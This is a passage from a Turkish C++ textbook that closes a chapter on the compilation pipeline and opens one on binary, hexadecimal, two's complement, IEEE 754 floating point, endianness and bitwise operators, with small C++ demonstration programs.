- **Devirtualization:** Virtual fonksiyon çağrıları, mümkünse doğrudan çağrıya dönüştürülür

---

## 1.8 — Tam Derleme Örneği: Baştan Sona

Tüm aşamaları **tek bir örnekle** izleyelim:

```cpp
// example.cpp
#include <cstdio>

constexpr int ARRAY_SIZE = 4;

int sum_array(const int* arr, int n) {
    int total = 0;
    for (int i = 0; i < n; i++) {
        total += arr[i];
    }
    return total;
}

int main() {
    int data[ARRAY_SIZE] = {10, 20, 30, 40};
    int result = sum_array(data, ARRAY_SIZE);
    printf("Toplam: %d\n", result);
    return 0;
}
```

```bash
# Aşama 1: Önişlemci
clang++ -E example.cpp -o example.ii

# Aşama 2-3: Lexing + Parsing + AST
clang++ -Xclang -ast-dump -fsyntax-only example.cpp

# Aşama 4: LLVM IR üretimi
clang++ -S -emit-llvm -O0 example.cpp -o example_O0.ll

# Aşama 5: Optimizasyon
clang++ -S -emit-llvm -O2 example.cpp -o example_O2.ll

# Aşama 6a: Assembly üretimi
clang++ -S -O2 example.cpp -o example.s

# Aşama 6b: Object file üretimi
clang++ -c -O2 example.cpp -o example.o

# Aşama 7: Linkleme
clang++ example.o -o example.exe
```

`-O2` ile `sum_array` fonksiyonu ne hale gelir? Eğer derleyici `ARRAY_SIZE = 4` olduğunu biliyorsa ve fonksiyon inline edilirse:

```nasm
; x86-64 Assembly (-O2, agresif optimizasyon):
; sum_array tamamen inline edildi, döngü açıldı:
mov     eax, dword ptr [rsp]      ; data[0] = 10
add     eax, dword ptr [rsp+4]    ; + data[1] = 20
add     eax, dword ptr [rsp+8]    ; + data[2] = 30
add     eax, dword ptr [rsp+12]   ; + data[3] = 40
; eax = 100 → printf'e aktarılır
```

Veya derleyici **constant folding** yapabilecek kadar agresifse:

```nasm
; Ultra-agresif optimizasyon:
mov     esi, 100                  ; Derleme zamanında hesaplandı!
lea     rdi, [rip + .L.str]      ; "Toplam: %d\n"
call    printf
```

**Tüm döngü, tüm dizi erişimleri, tüm fonksiyon çağrısı** → tek bir `mov esi, 100` talimatına indirgendi.

---

## 1.9 — Bölüm Özeti ve Çıkarımlar

| Aşama | Girdi | Çıktı | Kritik Kavram |
|-------|-------|-------|---------------|
| **Önişlemci** | `.cpp` + `.h` | Tek `.ii` dosyası | Metin substitution, include guard |
| **Lexer** | Karakter akışı | Token akışı | Longest match, DFA |
| **Parser** | Token akışı | AST | CFG, SSA concept, most vexing parse |
| **Semantic Analysis** | AST | Annotated AST | Tip kontrolü, overload resolution |
| **IR Generation** | Annotated AST | LLVM IR (.ll) | SSA form, phi nodes, GEP |
| **Optimization** | Unoptimized IR | Optimized IR | mem2reg, DCE, inlining, vectorization |
| **Code Generation** | Optimized IR | Object file (.o) | ISel, RegAlloc, calling conventions |
| **Linker** | Object files + libs | Executable | Symbol resolution, relocation, LTO |

### Temel Çıkarımlar:

1. **Derleyici bir kara kutu değildir.** Her aşamayı anlamak, daha performanslı kod yazmanızı sağlar.
2. **`-O0` ile `-O2` arasındaki fark dramatiktir.** Gerçek dünya projelerinde kolayca **2-10x** performans farkı görülür.
3. **LLVM IR okuyabilmek** sizi %99 geliştiriciden ayırır. Derleyicinin kodunuzu nasıl gördüğünü bilmek, optimizasyon kararlarınızı bilinçli hale getirir.
4. **Makro yerine `constexpr`**, **raw pointer yerine smart pointer** — modern C++ araçları, derleyiciye daha fazla bilgi verir ve daha iyi optimizasyona olanak tanır.
5. **Godbolt Compiler Explorer** (godbolt.org) günlük aracınız olmalıdır.

---

*Sonraki Bölüm: **Bölüm 2 — Enterprise CMake ve Modern Build Sistemleri***


# BÖLÜM 2: Veri Temsili — Binary, Hexadecimal, IEEE 754, Two's Complement ve Endianness

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Bilgisayar sadece 0 ve 1 anlar. Senin yazdığın her karakter, her sayı, her renk, her piksel — fiziksel bellekte sadece bir bit dizisidir. Bu diziyi okuyamayan mühendis, makinenin dilini bilmiyordur."*

---

## 2.0 — Bu Bölümde Ne Öğreneceksin?

Bu bölüm, kitabın geri kalanındaki **her şeyin** matematiksel altyapısıdır. PE header offset'lerini okumak, bellek adreslerini analiz etmek, ağ paketlerini parse etmek, floating-point hataları anlamak — hepsi bu bölüme dayanır.

Bu bölümün sonunda:

- **İkili (binary)** ve **onaltılı (hexadecimal)** sayı sistemlerini akıcı şekilde okuyabileceksin
- **Two's complement** ile negatif tam sayı temsilini anlayacaksın
- **IEEE 754** floating-point standardını bit düzeyinde okuyabileceksin
- **Endianness** (byte sıralaması) kavramını ve neden önemli olduğunu bileceksin
- **Bitwise operatörleri** (&, |, ^, ~, <<, >>) ile bayrak manipülasyonu yapabileceksin
- C++ ile çalışan bir **bit inspector** aracı yazacaksın

---

## 2.1 — Sayı Sistemleri: Binary, Octal, Decimal, Hexadecimal

### 🏘️ Köylü Mantığı

Saymayı 10'luk sistemle öğrendin çünkü 10 parmağın var. Ama bilgisayarın "parmakları" yok — sadece **iki durumu** var: elektrik var (1) veya yok (0). Bu yüzden bilgisayar **ikili (binary)** sistemle çalışır.

Ama `1010110011101001` gibi sayıları okumak insanlar için zordur. Bu yüzden her 4 bit'i tek bir simgeyle gösteririz — bu da **onaltılı (hexadecimal)** sistem. `1010110011101001` → `0xACE9`. Çok daha okunabilir.

### 🔬 Teknik Derinlik

#### 2.1.1 — Dört Kardeş Sayı Sistemi

| Özellik | Binary (2'lik) | Octal (8'lik) | Decimal (10'luk) | Hexadecimal (16'lık) |
|---------|----------------|---------------|------------------|---------------------|
| **Rakamlar** | 0, 1 | 0–7 | 0–9 | 0–9, A–F |
| **C++ prefix** | `0b` | `0` | (yok) | `0x` |
| **Kullanım** | Bitwise ops, bayraklar | Dosya izinleri (Unix) | İnsan arayüzü | Adresler, hex dump |
| **42 sayısı** | `0b00101010` | `052` | `42` | `0x2A` |

#### 2.1.2 — Binary ↔ Hex Dönüşümü (Ezbere Bilinmeli)

Her hex rakamı **tam 4 bit**'e karşılık gelir. Bu tablo ezberlenmelidir:

```
Hex    Binary      Decimal     |   Hex    Binary      Decimal
─────────────────────────────────────────────────────────────
 0     0000        0           |    8     1000        8
 1     0001        1           |    9     1001        9
 2     0010        2           |    A     1010        10
 3     0011        3           |    B     1011        11
 4     0100        4           |    C     1100        12
 5     0101        5           |    D     1101        13
 6     0110        6           |    E     1110        14
 7     0111        7           |    F     1111        15
```

**Dönüşüm örneği:**

```
  Hex:     0x  4    F    A    3
  Binary:  0100 1111 1010 0011

  Binary:  1101 0010 1110 0111
  Hex:     0x  D    2    E    7
```

Bu dönüşümü kafadan yapabilmek, PE header okurken, hex dump analiz ederken, WinDbg kullanırken **zorunludur**.

#### 2.1.3 — Bit, Byte, Word, DWORD, QWORD

```
1 bit      = 0 veya 1
1 nibble   = 4 bit  = 1 hex rakamı
1 byte     = 8 bit  = 2 hex rakamı  = 0x00 – 0xFF (0–255)
1 word     = 16 bit = 2 byte        = 0x0000 – 0xFFFF
1 dword    = 32 bit = 4 byte        = 0x00000000 – 0xFFFFFFFF
1 qword    = 64 bit = 8 byte        = 0x0000000000000000 – 0xFFFFFFFFFFFFFFFF
```

**Windows API tipleri:**

```cpp
// <windows.h> içindeki temel tipler:
typedef unsigned char       BYTE;    // 1 byte  =  8 bit
typedef unsigned short      WORD;    // 2 byte  = 16 bit
typedef unsigned long       DWORD;   // 4 byte  = 32 bit
typedef unsigned __int64    QWORD;   // 8 byte  = 64 bit
typedef unsigned long       ULONG;   // 4 byte  = 32 bit
typedef unsigned __int64    ULONG64; // 8 byte  = 64 bit
```

### 📌 Mini Örnek: Sayı Sistemi Dönüştürücü

```cpp
// number_systems.cpp
// Derleme: cl /EHsc /W4 /std:c++17 number_systems.cpp

#include <iostream>
#include <bitset>
#include <iomanip>
#include <string>
#include <cstdint>

void ShowRepresentations(uint64_t value, const std::string& label) {
    std::cout << "\n  " << label << " = " << value << " (decimal)" << std::endl;
    std::cout << "    Hex   : 0x" << std::hex << std::uppercase 
              << std::setfill('0') << std::setw(16) << value << std::endl;
    std::cout << "    Binary: " << std::bitset<64>(value) << std::endl;
    std::cout << "    Oct   : 0" << std::oct << value << std::endl;
    std::cout << std::dec; // decimal'a geri dön
    
    // Byte'lara ayır (big-endian sırayla göster)
    std::cout << "    Bytes : ";
    for (int i = 7; i >= 0; i--) {
        uint8_t byte = (value >> (i * 8)) & 0xFF;
        std::cout << std::hex << std::setfill('0') << std::setw(2) 
                  << static_cast<int>(byte) << " ";
    }
    std::cout << std::dec << std::endl;
}

int main() {
    std::cout << "=== Sayi Sistemi Donusturucu ===" << std::endl;
    
    // C++ literal notasyonları
    int dec = 42;             // Decimal
    int hex = 0x2A;           // Hexadecimal
    int bin = 0b00101010;     // Binary (C++14)
    int oct = 052;            // Octal (dikkat: başında 0 var!)
    
    std::cout << "\n-- Ayni sayi, farkli notasyonlar --" << std::endl;
    std::cout << "  Decimal: " << dec << std::endl;
    std::cout << "  Hex    : " << hex << std::endl;
    std::cout << "  Binary : " << bin << std::endl;
    std::cout << "  Octal  : " << oct << std::endl;
    std::cout << "  Hepsi ayni mi? " 
              << (dec == hex && hex == bin && bin == oct ? "EVET" : "HAYIR") 
              << std::endl;
    
    // PE Header'da karşılaşacağın tipik değerler
    ShowRepresentations(0x5A4D, "MZ Signature (DOS Header)");
    ShowRepresentations(0x00004550, "PE Signature");
    ShowRepresentations(0x8664, "IMAGE_FILE_MACHINE_AMD64");
    ShowRepresentations(0x0000000140000000ULL, "Tipik x64 ImageBase");
    ShowRepresentations(0x7FFE0000, "SharedUserData adresi");
    
    // Bit digit separator (C++14) — okunabilirlik
    uint64_t bigNum = 0xFF'FF'FF'FF'FF'FF'FF'FFULL; // digit separator
    int million = 1'000'000;                          // decimal separator
    int flags = 0b1010'0011'1100'0001;               // binary separator
    
    std::cout << "\n-- C++14 Digit Separator --" << std::endl;
    std::cout << "  0xFF'FF'...'FF = " << bigNum << std::endl;
    std::cout << "  1'000'000      = " << million << std::endl;
    std::cout << "  0b1010'0011... = " << flags << std::endl;
    
    return 0;
}
```

---

## 2.2 — Tam Sayı Temsili: Unsigned, Signed ve Two's Complement

### 🏘️ Köylü Mantığı

8 lamban var. Her lambayı açık (1) veya kapalı (0) yapabilirsin. Bu 8 lambayla **256 farklı kombinasyon** yapabilirsin (2⁸). Eğer hepsini "pozitif sayılar" için kullanırsan: 0–255 arasını temsil edersin.

Ama negatif sayılar da lazım! Çözüm: en soldaki lambayı "işaret lambası" olarak kullan. Açıksa negatif, kapalıysa pozitif. Ama bu basit yöntem (sign-magnitude) problemli — iki tane sıfır var (+0 ve -0). 

Bilgisayarlar bunun yerine **two's complement** kullanır. Bu yöntemde toplama ve çıkarma aynı devre ile yapılır ve tek bir sıfır vardır.

### 🔬 Teknik Derinlik

#### 2.2.1 — Unsigned (İşaretsiz) Tam Sayılar

Tüm bitler değer taşır. n bit ile 0'dan 2ⁿ-1'e kadar:

```
8-bit unsigned:
  0000 0000 = 0
  0000 0001 = 1
  0111 1111 = 127
  1000 0000 = 128
  1111 1111 = 255

Aralık: [0, 255]
```

#### 2.2.2 — Two's Complement (İkiye Tümleyen)

**Neden two's complement?**
1. Toplama ve çıkarma aynı devre ile yapılır (donanım basitliği)
2. Tek bir sıfır vardır (sign-magnitude'de +0 ve -0 ayrıydı)
3. Taşma (overflow) tespit mekanizması donanımda kolay

**Negatif sayı bulma kuralı: Tüm bitleri ters çevir + 1 ekle.**

```
Örnek: 8-bit signed'da -42'yi bul

  Adım 1: +42'nin binary'si  = 0010 1010
  Adım 2: Bitleri ters çevir  = 1101 0101  (one's complement)
  Adım 3: +1 ekle             = 1101 0110  (two's complement)

  Doğrulama: 0010 1010 + 1101 0110 = 1 0000 0000  
             (taşma biti atılır → 0000 0000 = 0 ✓)
```

**8-bit signed tablo:**

```
Binary        Unsigned    Signed (Two's Complement)
────────      ────────    ─────────────────────────
0000 0000     0           0
0000 0001     1           1
0111 1110     126         126
0111 1111     127         127        ← maksimum pozitif
1000 0000     128         -128       ← minimum negatif (dikkat!)
1000 0001     129         -127
1111 1110     254         -2
1111 1111     255         -1         ← hepsi 1 = -1
```

**Neden `1111 1111` = -1?**
Tüm bitleri 1 olan sayı + 1 = 0 (taşma ile). Yani `x + 1 = 0` → `x = -1`.

#### 2.2.3 — Aralıklar ve Taşma

| Tip | Boyut | Min | Max |
|-----|-------|-----|-----|
| `int8_t` / `signed char` | 8 bit | -128 | 127 |
| `uint8_t` / `unsigned char` | 8 bit | 0 | 255 |
| `int16_t` / `short` | 16 bit | -32,768 | 32,767 |
| `uint16_t` / `unsigned short` | 16 bit | 0 | 65,535 |
| `int32_t` / `int` | 32 bit | -2,147,483,648 | 2,147,483,647 |
| `uint32_t` / `unsigned int` | 32 bit | 0 | 4,294,967,295 |
| `int64_t` / `long long` | 64 bit | -9.2×10¹⁸ | 9.2×10¹⁸ |
| `uint64_t` / `unsigned long long` | 64 bit | 0 | 1.8×10¹⁹ |

**Signed integer overflow = Undefined Behavior (UB)!**

```cpp
int32_t x = INT32_MAX;  // 2,147,483,647
x = x + 1;              // UB! Derleyici istediğini yapabilir.
                         // Pratikte genellikle -2,147,483,648 olur ama GARANTİ YOK.

uint32_t y = UINT32_MAX; // 4,294,967,295
y = y + 1;               // Tanımlı: y = 0 (wrap-around, modular arithmetic)
```

> **⚠️ Güvenlik:** Signed overflow UB olduğu için derleyici, "bu asla taşmaz" varsayımıyla optimizasyon yapabilir. Bu, özellikle bounds-check'lerin silinmesine neden olup **güvenlik açıkları** yaratabilir.

### 📌 Mini Örnek: Two's Complement Görselleştirme

```cpp
// twos_complement.cpp
// Derleme: cl /EHsc /W4 /std:c++17 twos_complement.cpp

#include <iostream>
#include <bitset>
#include <cstdint>
#include <limits>
#include <iomanip>

// Bir tam sayının bellekteki bit temsilini göster
template<typename T>
void ShowBits(const char* label, T value) {
    constexpr int bits = sizeof(T) * 8;
    
    // unsigned versiyona reinterpret et (bit pattern'i korumak için)
    using Unsigned = std::conditional_t<sizeof(T)==1, uint8_t,
                     std::conditional_t<sizeof(T)==2, uint16_t,
                     std::conditional_t<sizeof(T)==4, uint32_t, uint64_t>>>;
    
    Unsigned raw;
    std::memcpy(&raw, &value, sizeof(T));
    
    std::cout << "  " << std::setw(22) << std::left << label << " = ";
    
    // Bit'leri gruplar halinde göster
    for (int i = bits - 1; i >= 0; i--) {
        std::cout << ((raw >> i) & 1);
        if (i > 0 && i % 4 == 0) std::cout << "'";
    }
    
    // Decimal değer ve hex
    if constexpr (std::is_signed_v<T>) {
        std::cout << "  (signed: " << static_cast<int64_t>(value) << ")";
    } else {
        std::cout << "  (unsigned: " << static_cast<uint64_t>(value) << ")";
    }
    std::cout << "  [0x" << std::hex << std::setfill('0') 
              << std::setw(sizeof(T)*2) << static_cast<uint64_t>(raw) << "]";
    std::cout << std::dec << std::setfill(' ') << std::endl;
}

int main() {
    std::cout << "=== Two's Complement Gorsellestirme ===" << std::endl;
    
    // ── 8-bit signed ──
    std::cout << "\n-- 8-bit Signed (int8_t) --" << std::endl;
    ShowBits<int8_t>("0", 0);
    ShowBits<int8_t>("1", 1);
    ShowBits<int8_t>("42", 42);
    ShowBits<int8_t>("127 (MAX)", 127);
    ShowBits<int8_t>("-1", -1);
    ShowBits<int8_t>("-42", -42);
    ShowBits<int8_t>("-128 (MIN)", -128);
    
    // ── Negatif sayı bulma ──
    std::cout << "\n-- Negasyon Kaniti: 42 + (-42) = 0 --" << std::endl;
    int8_t a = 42, b = -42;
    ShowBits<int8_t>("+42", a);
    ShowBits<int8_t>("-42", b);
    ShowBits<int8_t>("Toplam", static_cast<int8_t>(a + b));
    
    // ── Cast tehlikeleri ──
    std::cout << "\n-- Cast Tehlikeleri --" << std::endl;
    
    uint8_t u8 = 200;      // unsigned: 200
    int8_t  s8 = static_cast<int8_t>(u8);  // reinterpret: -56
    std::cout << "  uint8_t 200 → int8_t: " << static_cast<int>(s8) 
              << " (bit pattern ayni, yorum farkli!)" << std::endl;
    ShowBits<uint8_t>("200 (unsigned)", u8);
    ShowBits<int8_t>("-56 (signed)", s8);
    std::cout << "  Bit pattern AYNI — sadece yorumlama degisti!" << std::endl;
    
    // ── 32-bit sınır değerleri ──
    std::cout << "\n-- 32-bit Sinir Degerleri --" << std::endl;
    ShowBits<int32_t>("INT32_MAX", INT32_MAX);
    ShowBits<int32_t>("INT32_MIN", INT32_MIN);
    ShowBits<uint32_t>("UINT32_MAX", UINT32_MAX);
    
    // ── Neden -(-128) problemi? ──
    std::cout << "\n-- Asimetri: |MIN| > MAX --" << std::endl;
    std::cout << "  int8_t  MIN = -128, MAX = 127  → |MIN| > MAX!" << std::endl;
    std::cout << "  int32_t MIN = " << INT32_MIN << ", MAX = " << INT32_MAX << std::endl;
    std::cout << "  -INT32_MIN = Undefined Behavior! (negasyonu temsil edilemez)" << std::endl;
    
    // ── Unsigned wrap-around ──
    std::cout << "\n-- Unsigned Wrap-Around (Tanim İci) --" << std::endl;
    uint8_t wrap = 255;
    ShowBits<uint8_t>("255", wrap);
    wrap++;
    ShowBits<uint8_t>("255 + 1", wrap);
    std::cout << "  → Sonuc: " << static_cast<int>(wrap) << " (wrap-around)" << std::endl;
    
    return 0;
}
```

---

## 2.3 — IEEE 754: Floating-Point Sayı Temsili

### 🏘️ Köylü Mantığı

Para sayarken 42.75 TL diyebilirsin — tam sayı kısmı (42) ve ondalık kısmı (75) var. Ama bilgisayar bunu nasıl saklar? Binary'de ondalık nokta yok ki!

Çözüm: bilimsel gösterim. 42.75'i `1.0101011 × 2⁵` şeklinde yazarsın. Üç parçayı saklarsın:
1. **İşaret (sign):** pozitif mi negatif mi
2. **Üs (exponent):** noktayı nereye koyacağımı belirler
3. **Kesir (mantissa/fraction):** anlamlı rakamlar

### 🔬 Teknik Derinlik

#### 2.3.1 — IEEE 754 Formatları

```
Single Precision (float — 32 bit):
┌──────┬──────────┬───────────────────────────┐
│ Sign │ Exponent │         Fraction          │
│ 1bit │  8 bit   │         23 bit            │
└──────┴──────────┴───────────────────────────┘
  [31]    [30:23]          [22:0]

Double Precision (double — 64 bit):
┌──────┬───────────┬──────────────────────────────────────────────────┐
│ Sign │ Exponent  │                    Fraction                     │
│ 1bit │  11 bit   │                    52 bit                       │
└──────┴───────────┴──────────────────────────────────────────────────┘
  [63]    [62:52]                      [51:0]
```

**Değer hesaplama formülü:**

```
Normal sayılar:   (-1)^S × 2^(E - bias) × 1.F
                  (1.F = "implicit leading 1" + fraction bitleri)
                  
bias (float)  = 127
bias (double) = 1023
```

**Örnek: 42.75'in float temsili**

```
  Adım 1: 42.75'i binary'ye çevir
    42 = 32+8+2 = 101010
    0.75 = 0.5 + 0.25 = 0.11
    42.75 = 101010.11
    
  Adım 2: Normalize et (1.xxxxx × 2^n formatı)
    101010.11 = 1.0101011 × 2^5
    
  Adım 3: IEEE 754 alanlarını belirle
    Sign = 0 (pozitif)
    Exponent = 5 + 127 (bias) = 132 = 1000'0100
    Fraction = 0101011 0000 0000 0000 0000 (23 bit, "1." kısmı saklanmaz)
    
  Sonuç: 0 | 10000100 | 01010110000000000000000
  Hex:   0x42AB0000
```

#### 2.3.2 — Özel Değerler

| Exponent | Fraction | Değer | Açıklama |
|----------|----------|-------|----------|
| `0000...0` | `0000...0` | **±0** | Pozitif ve negatif sıfır (eşit sayılır) |
| `0000...0` | `≠0` | **Denormal** | Çok küçük sayılar (implicit 1 yok, 0.F × 2⁻¹²⁶) |
| `1111...1` | `0000...0` | **±Infinity** | 1/0 sonucu |
| `1111...1` | `≠0` | **NaN** | 0/0, √(-1) sonucu (Not a Number) |

#### 2.3.3 — Floating-Point Tuzakları

```cpp
// TUZAK 1: Eşitlik kontrolü
float a = 0.1f + 0.2f;
float b = 0.3f;
std::cout << (a == b);  // 0 (FALSE!) — 0.1 binary'de sonsuz tekrar eden kesir!
// 0.1 ≈ 0.000110011001100110011... (sonsuza kadar tekrar)

// DOĞRU YÖNTEM: epsilon karşılaştırma
bool equal = std::fabs(a - b) < std::numeric_limits<float>::epsilon();

// TUZAK 2: Büyük + küçük
float big = 1e10f;        // 10,000,000,000
float small_val = 1.0f;
float result = big + small_val - big;
std::cout << result;       // 0.0 (1.0 kaybedildi! — precision kazıntısı)

// TUZAK 3: Karşılaştırma
double x = 1e308;           // double max'a yakın
double y = x * 2.0;         // Infinity
std::cout << std::isinf(y); // true

double z = 0.0 / 0.0;      // NaN
std::cout << (z == z);      // false! NaN hiçbir şeye eşit değil, kendisine bile!
```

### 📌 Mini Örnek: IEEE 754 Bit Inspector

```cpp
// ieee754_inspector.cpp
// Derleme: cl /EHsc /W4 /std:c++17 ieee754_inspector.cpp

#include <iostream>
#include <bitset>
#include <cstdint>
#include <cstring>
#include <cmath>
#include <iomanip>
#include <limits>

void InspectFloat(float value) {
    uint32_t bits;
    std::memcpy(&bits, &value, 4); // bit pattern'i koru (strict aliasing safe)
    
    uint32_t sign     = (bits >> 31) & 1;
    uint32_t exponent = (bits >> 23) & 0xFF;
    uint32_t fraction = bits & 0x7FFFFF;
    
    std::cout << "\n  float " << std::setw(15) << value << " = 0x" 
              << std::hex << std::setfill('0') << std::setw(8) << bits 
              << std::dec << std::setfill(' ') << std::endl;
    std::cout << "    Sign     : " << sign << " (" << (sign ? "negatif" : "pozitif") << ")" << std::endl;
    std::cout << "    Exponent : " << exponent << " (bias'siz: " << (static_cast<int>(exponent) - 127) << ")" << std::endl;
    std::cout << "    Fraction : 0x" << std::hex << std::setfill('0') << std::setw(6) << fraction 
              << " = " << std::bitset<23>(fraction) << std::dec << std::setfill(' ') << std::endl;
    
    // Kategori
    std::cout << "    Kategori : ";
    if (exponent == 0 && fraction == 0) std::cout << (sign ? "-0" : "+0") << std::endl;
    else if (exponent == 0)            std::cout << "Denormal (subnormal)" << std::endl;
    else if (exponent == 255 && fraction == 0) std::cout << (sign ? "-Infinity" : "+Infinity") << std::endl;
    else if (exponent == 255)          std::cout << "NaN" << std::endl;
    else                               std::cout << "Normal" << std::endl;
}

void InspectDouble(double value) {
    uint64_t bits;
    std::memcpy(&bits, &value, 8);
    
    uint64_t sign     = (bits >> 63) & 1;
    uint64_t exponent = (bits >> 52) & 0x7FF;
    uint64_t fraction = bits & 0xFFFFFFFFFFFFFULL;
    
    std::cout << "\n  double " << std::setw(20) << value << " = 0x" 
              << std::hex << std::setfill('0') << std::setw(16) << bits 
              << std::dec << std::setfill(' ') << std::endl;
    std::cout << "    Sign     : " << sign << std::endl;
    std::cout << "    Exponent : " << exponent << " (bias'siz: " << (static_cast<int>(exponent) - 1023) << ")" << std::endl;
    std::cout << "    Fraction : 0x" << std::hex << std::setfill('0') << std::setw(13) << fraction 
              << std::dec << std::setfill(' ') << std::endl;
}

int main() {
    std::cout << "=== IEEE 754 Bit Inspector ===" << std::endl;
    
    // Normal sayılar
    std::cout << "\n-- Normal Sayilar --" << std::endl;
    InspectFloat(1.0f);
    InspectFloat(-1.0f);
    InspectFloat(42.75f);
    InspectFloat(0.1f);        // Sonsuz tekrarlı kesir!
    InspectFloat(0.15625f);    // 1/2^3 + 1/2^5 = tam temsil
    
    // Özel değerler
    std::cout << "\n-- Ozel Degerler --" << std::endl;
    InspectFloat(0.0f);
    InspectFloat(-0.0f);
    InspectFloat(INFINITY);
    InspectFloat(-INFINITY);
    InspectFloat(NAN);
    InspectFloat(std::numeric_limits<float>::min());      // En küçük normal
    InspectFloat(std::numeric_limits<float>::denorm_min()); // En küçük denormal
    
    // Float precision problemi
    std::cout << "\n-- Precision Problemi --" << std::endl;
    float a = 0.1f + 0.2f;
    float b = 0.3f;
    std::cout << "  0.1f + 0.2f = " << std::setprecision(20) << a << std::endl;
    std::cout << "  0.3f        = " << std::setprecision(20) << b << std::endl;
    std::cout << "  Esit mi?    : " << (a == b ? "EVET" : "HAYIR") << std::endl;
    std::cout << "  Fark        : " << std::setprecision(20) << (a - b) << std::endl;
    
    // Double precision
    std::cout << "\n-- Double Precision --" << std::endl;
    InspectDouble(42.75);
    InspectDouble(0.1);
    
    return 0;
}
```

---

## 2.4 — Endianness: Byte Sıralaması

### 🏘️ Köylü Mantığı

"Yüz kırk iki" sayısını düşünün. Türkçe'de büyükten küçüğe yazarız: 142. Ama bazı kültürlerde küçükten büyüğe yazılır: 241.

Bilgisayarlarda da byte'lar iki farklı sırayla saklanabilir:
- **Big-Endian:** Büyük byte önce (insan okuma sırası, ağ protokolleri)
- **Little-Endian:** Küçük byte önce (Intel/AMD x86, ARM)

### 🔬 Teknik Derinlik

#### 2.4.1 — Little-Endian vs Big-Endian

```
0x12345678 sayısının bellek düzeni:

Big-Endian (Network Byte Order, Motorola, SPARC):
  Adres:  0x00  0x01  0x02  0x03
  Değer:  0x12  0x34  0x56  0x78    ← En anlamlı byte (MSB) ilk adreste

Little-Endian (Intel x86/x64, ARM default):
  Adres:  0x00  0x01  0x02  0x03
  Değer:  0x78  0x56  0x34  0x12    ← En az anlamlı byte (LSB) ilk adreste
```

**Neden önemli?**

1. **PE dosya analizi:** PE header'daki `e_lfanew = F8 00 00 00` → little-endian'da `0x000000F8` demek.
2. **Ağ programlama:** TCP/IP paketleri big-endian (network byte order). `htons()` ve `ntohs()` fonksiyonları dönüşüm yapar.
3. **Hex dump okuma:** WinDbg, HxD gibi araçlarda verileri doğru yorumlamak için endianness bilmek zorunlu.
4. **Cross-platform:** Dosya formatları tasarlarken endianness belirtilmeli.

#### 2.4.2 — Windows'ta Endianness Dönüşümü

```cpp
#include <winsock2.h>    // htons, htonl, ntohs, ntohl
#include <intrin.h>      // _byteswap_ushort, _byteswap_ulong, _byteswap_uint64

// Host → Network (Little → Big)
uint16_t port_network = htons(8080);         // 0x1F90 → 0x901F
uint32_t ip_network   = htonl(0xC0A80001);   // 192.168.0.1

// Network → Host (Big → Little)
uint16_t port_host = ntohs(port_network);    // 0x901F → 0x1F90
uint32_t ip_host   = ntohl(ip_network);

// MSVC intrinsic (derleyici tek bir BSWAP talimatıyla değiştirir)
uint32_t swapped = _byteswap_ulong(0x12345678);   // → 0x78563412
uint64_t swapped64 = _byteswap_uint64(0x0102030405060708ULL);

// C++23: std::byteswap<T>()
// #include <bit>
// auto sw = std::byteswap(0x12345678u);  // C++23
```

### 📌 Mini Örnek: Endianness Detector

```cpp
// endianness.cpp
// Derleme: cl /EHsc /W4 /std:c++17 endianness.cpp

#include <iostream>
#include <cstdint>
#include <cstring>
#include <iomanip>

// Sistemin endianness'ını çalışma zamanında tespit et
bool IsLittleEndian() {
    uint32_t test = 1;             // 0x00000001
    auto* byte = reinterpret_cast<uint8_t*>(&test);
    return byte[0] == 1;           // İlk byte 1 ise little-endian
}

// Bellekteki byte düzenini göster
void ShowMemoryLayout(const void* ptr, size_t size, const char* label) {
    auto* bytes = static_cast<const uint8_t*>(ptr);
    std::cout << "  " << std::setw(20) << std::left << label << " → Bellek: [";
    for (size_t i = 0; i < size; i++) {
        if (i > 0) std::cout << " ";
        std::cout << std::hex << std::setfill('0') << std::setw(2) 
                  << static_cast<int>(bytes[i]);
    }
    std::cout << "]" << std::dec << std::setfill(' ') << std::endl;
}

int main() {
    std::cout << "=== Endianness Demo ===" << std::endl;
    std::cout << "  Sistem: " << (IsLittleEndian() ? "Little-Endian" : "Big-Endian")
              << std::endl;
    
    // ── Farklı boyutlarda sayıların bellek düzeni ──
    std::cout << "\n-- Bellek Duzeni --" << std::endl;
    
    uint16_t val16 = 0x1234;
    uint32_t val32 = 0x12345678;
    uint64_t val64 = 0x0102030405060708ULL;
    
    ShowMemoryLayout(&val16, sizeof(val16), "0x1234 (16-bit)");
    ShowMemoryLayout(&val32, sizeof(val32), "0x12345678 (32-bit)");
    ShowMemoryLayout(&val64, sizeof(val64), "0x01..08 (64-bit)");
    
    // ── PE Header örneği ──
    std::cout << "\n-- PE Header Okuma Ornegi --" << std::endl;
    // Hex dump'ta şunu gördüğünü düşün: "4D 5A 90 00"
    uint8_t dosHeader[] = { 0x4D, 0x5A, 0x90, 0x00 };
    
    // İlk 2 byte'ı uint16_t olarak oku
    uint16_t magic;
    std::memcpy(&magic, dosHeader, 2);
    std::cout << "  Hex dump : 4D 5A 90 00" << std::endl;
    std::cout << "  uint16_t : 0x" << std::hex << magic << std::dec << std::endl;
    std::cout << "  Little-endian yorumu: 0x5A4D = 'MZ' (DOS signature ✓)" << std::endl;
    
    // ── Network byte order ──
    std::cout << "\n-- Network Byte Order --" << std::endl;
    uint16_t port = 8080;
    uint8_t host_bytes[2], net_bytes[2];
    
    std::memcpy(host_bytes, &port, 2);
    uint16_t net_port = _byteswap_ushort(port);
    std::memcpy(net_bytes, &net_port, 2);
    
    std::cout << "  Port 8080 (0x1F90):" << std::endl;
    ShowMemoryLayout(host_bytes, 2, "Host order");
    ShowMemoryLayout(net_bytes, 2, "Network order");
    
    return 0;
}
```

---

## 2.5 — Bitwise Operatörleri ve Bayrak Manipülasyonu

### 🏘️ Köylü Mantığı

Bir ampul paneli düşünün. 8 ampulün var, her biri bir özelliği kontrol ediyor: ışık, fan, alarm, kilit... Tek bir sayı ile (8 bit) tüm açık/kapalı durumlarını kontrol edebilirsin. İşte bitwise operatörler bu panelin kontrol butonlarıdır.

### 🔬 Teknik Derinlik

#### 2.5.1 — Altı Bitwise Operatör

```
Operatör    Adı             Örnek (8-bit)          Sonuç
────────    ──────────      ─────────────────      ──────
   &        AND             1010'0011 & 1100'1010  1000'0010
   |        OR              1010'0011 | 1100'1010  1110'1011
   ^        XOR             1010'0011 ^ 1100'1010  0110'1001
   ~        NOT (bitwise)   ~1010'0011             0101'1100
   <<       Left Shift      0000'0001 << 3         0000'1000
   >>       Right Shift     1000'0000 >> 3         0001'0000 (unsigned)
```

